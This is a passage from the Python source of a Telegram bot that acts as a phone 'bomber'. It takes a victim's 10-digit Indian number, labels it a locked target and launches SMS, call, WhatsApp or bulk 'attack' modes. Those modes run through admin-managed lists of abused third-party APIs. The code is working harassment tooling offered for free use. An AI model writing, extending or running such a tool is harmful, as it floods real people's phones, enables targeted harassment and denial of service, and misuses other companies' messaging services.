                bot.reply_to(message, f"❌ {sc('Invalid Format!')} <code>name|url|method|headers|body|category</code>", parse_mode="HTML", reply_markup=kb)
                del admin_data[chat_id]
                return

            name = parts[0].strip()
            url = parts[1].strip()
            method = parts[2].strip().upper() if len(parts) > 2 else "GET"
            headers = {}
            if len(parts) > 3 and parts[3].strip():
                for h in parts[3].split(","):
                    if ":" in h:
                        k, v = h.split(":", 1)
                        headers[k.strip()] = v.strip()
            body = parts[4].strip() if len(parts) > 4 else None
            category = parts[5].strip() if len(parts) > 5 else "sms"

            new_api = ApiConfig(name, url, method, headers, body, category)
            ALL_APIS.append(new_api)
            if category == "call":
                CALL_APIS.append(new_api)
            elif category == "whatsapp":
                WHATSAPP_APIS.append(new_api)
            else:
                SMS_APIS.append(new_api)

            bot.reply_to(
                message,
                f"✅ <b>{sc('Api Added!')}</b>\n<blockquote>📛 {esc(name)}\n📌 {method} | 📂 {esc(category)}\n📡 {sc('Total Apis')}: <code>{len(ALL_APIS)}</code></blockquote>",
                parse_mode="HTML",
                reply_markup=kb,
            )
        except Exception as e:
            bot.reply_to(message, f"❌ {sc('Error')}: <code>{esc(str(e))}</code>", parse_mode="HTML", reply_markup=kb)
        del admin_data[chat_id]

    elif action == "remove_api_waiting":
        name_to_remove = text.strip()
        found = False
        for i, api in enumerate(ALL_APIS):
            if api.name == name_to_remove:
                ALL_APIS.pop(i)
                found = True
                break

        if found:
            CALL_APIS.clear()
            SMS_APIS.clear()
            WHATSAPP_APIS.clear()
            for api in ALL_APIS:
                if api.category == "call":
                    CALL_APIS.append(api)
                elif api.category == "whatsapp":
                    WHATSAPP_APIS.append(api)
                else:
                    SMS_APIS.append(api)
            bot.reply_to(
                message,
                f"✅ <b>{sc('Api Removed')}:</b> <code>{esc(name_to_remove)}</code>\n📡 {sc('Total Apis')}: <code>{len(ALL_APIS)}</code>",
                parse_mode="HTML",
                reply_markup=kb,
            )
        else:
            bot.reply_to(message, f"❌ {sc('Api')} <code>{esc(name_to_remove)}</code> {sc('Not Found!')}", parse_mode="HTML", reply_markup=kb)
        del admin_data[chat_id]


# ============================================================
# /cancel COMMAND
# ============================================================
@bot.message_handler(commands=['cancel'])
def cmd_cancel(message):
    chat_id = message.chat.id
    if chat_id in admin_data:
        del admin_data[chat_id]
        bot.reply_to(message, f"❌ {sc('Action Cancelled.')}", parse_mode="HTML", reply_markup=main_keyboard(chat_id))
    else:
        bot.reply_to(message, f"ℹ️ {sc('Nothing Pending.')}", parse_mode="HTML", reply_markup=main_keyboard(chat_id))


# ============================================================
# HANDLE ALL MESSAGES (NUMBER DETECTION + BULK MIX)
# ============================================================
ALL_KNOWN_BUTTONS = {
    BTN_MIX, BTN_BULK_MIX, BTN_CALL, BTN_SMS, BTN_WHATSAPP,
    BTN_STATUS, BTN_PROFILE, BTN_THEME, BTN_GUIDE, BTN_STOP,
    BTN_STOP_NOW, BTN_REFRESH, BTN_NEW_ATTACK, BTN_MAIN_MENU,
    BTN_VERIFY, BTN_ADMIN, "/cancel", "/start", "/help",
} | set(THEME_BTN_MAP.keys()) | ADMIN_BTNS


@bot.message_handler(func=lambda m: (m.text or "") not in ALL_KNOWN_BUTTONS and m.chat.id not in admin_data)
@join_channel_required
def handle_all(message):
    chat_id = message.chat.id
    text = (message.text or "").strip()

    if admin_db.is_banned(chat_id) and chat_id not in ADMIN_IDS:
        bot.reply_to(message, f"🚫 <b>{sc('You Are Banned.')}</b>", parse_mode="HTML")
        return

    user_data.users.setdefault(chat_id, {})
    username = message.from_user.username or message.from_user.first_name
    pending = user_data.users[chat_id].get("pending_mode")

    # Handle Bulk MIX input
    if pending == "bulk_mix_confirm":
        nums = [n.strip() for n in text.split(",") if n.strip()]
        valid_nums = [''.join(filter(str.isdigit, n))[-10:] for n in nums if len(''.join(filter(str.isdigit, n))) >= 10]
        if len(valid_nums) < 2:
            bot.reply_to(
                message,
                f"❌ <b>{sc('Send At Least 2 Valid 10-Digit Numbers!')}</b>\n"
                f"<blockquote>📌 {sc('Example')}: <code>9876543210, 9876543211, 9876543212</code></blockquote>",
                parse_mode="HTML",
                reply_markup=main_keyboard(chat_id),
            )
            return

        del user_data.users[chat_id]["pending_mode"]
        target_batch = valid_nums[:3]
        success, msg = bomber.start(chat_id, target_batch[0], "bulk_mix", username=username, phones_list=target_batch)
        if not success:
            bot.reply_to(message, msg, parse_mode="HTML", reply_markup=main_keyboard(chat_id))
        return

    # Detect single phone number
    digits = ''.join(filter(str.isdigit, text))
    if len(digits) >= 10:
        phone = digits[-10:]
        user_data.users[chat_id]["phone"] = phone

        if pending:
            mode = pending
            del user_data.users[chat_id]["pending_mode"]
            success, msg = bomber.start(chat_id, phone, mode, username=username)
            if not success:
                bot.reply_to(message, msg, parse_mode="HTML", reply_markup=main_keyboard(chat_id))
        else:
            send_typing(chat_id, 0.2)
            bot.reply_to(
                message,
                f"🎯 <b>{sc('Target Locked')}</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"<blockquote>📱 <b>{sc('Number')}:</b> <code>+91 {phone}</code>\n"
                f"🔓 <b>{sc('Server Status')}:</b> <code>{sc('Ready • 100% Free')}</code></blockquote>\n"
                f"👇 <i>{sc('Select Attack Mode From Keyboard Below:')}</i>",
                parse_mode="HTML",
                reply_markup=mode_select_keyboard(chat_id),
            )
        return

    # Keyword + phone
    if "bomb" in text.lower() or "karo" in text.lower():
        nums = re.findall(r'\d{10,}', text)
        if nums:
            phone = nums[0][-10:]
            user_data.users[chat_id]["phone"] = phone
            bot.reply_to(
                message,
                f"🎯 <b>{sc('Target Locked')}:</b> <code>+91 {phone}</code>\n👇 {sc('Select Mode Below:')}",
                parse_mode="HTML",
                reply_markup=mode_select_keyboard(chat_id),
            )
            return

    # Clean fallback
    send_typing(chat_id, 0.15)
    bot.reply_to(
        message,
        f"💡 <b>{sc('How To Launch')}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>"
        f"1️⃣ {sc('Send Any 10-Digit Number')} (e.g. <code>9876543210</code>)\n"
        f"2️⃣ {sc('Tap Any Coloured Mode Button Below')}\n"
        f"3️⃣ {sc('Or Send')} /start {sc('To Open Server Dashboard')}"
        f"</blockquote>",
        parse_mode="HTML",
        reply_markup=main_keyboard(chat_id),
    )


# ============================================================
# MAIN
# ============================================================
if __name__ == "__main__":
    print(f"⚡ {BOT_BRAND_NAME} ({BOT_VERSION})")
    print(f"🔓 {sc('Mode')}: 100% {sc('Free Unlimited')} ({sc('No Inline Keyboards')})")
    print(f"🎨 {sc('Button Themes')}: {', '.join(THEAM_DB.keys())} (api_kwargs style active)")
    print(f"📊 {sc('Total Apis')}: {len(ALL_APIS)} (Call: {len(CALL_APIS)}, SMS: {len(SMS_APIS)}, WhatsApp: {len(WHATSAPP_APIS)})")
    print(f"⚡ {sc('Max Workers')}: {MAX_WORKERS} (SMS: {SMS_MAX_WORKERS} with Auto-Retry)")
    print(f"✨ {sc('Live Typing Ui')}: {'ENABLED' if LIVE_TYPING_ENABLED else 'DISABLED'}")
    print(f"✅ {sc('Server Running! Press Ctrl+C To Stop.')}")
    try:
        bot.infinity_polling(timeout=60, long_polling_timeout=60)
    except KeyboardInterrupt:
        print(f"\n🛑 {sc('Stopping All Sessions...')}")
        stopped = bomber.stop_all()
        print(f"✅ {sc('Stopped')} {stopped} {sc('Sessions. Bye!')}")
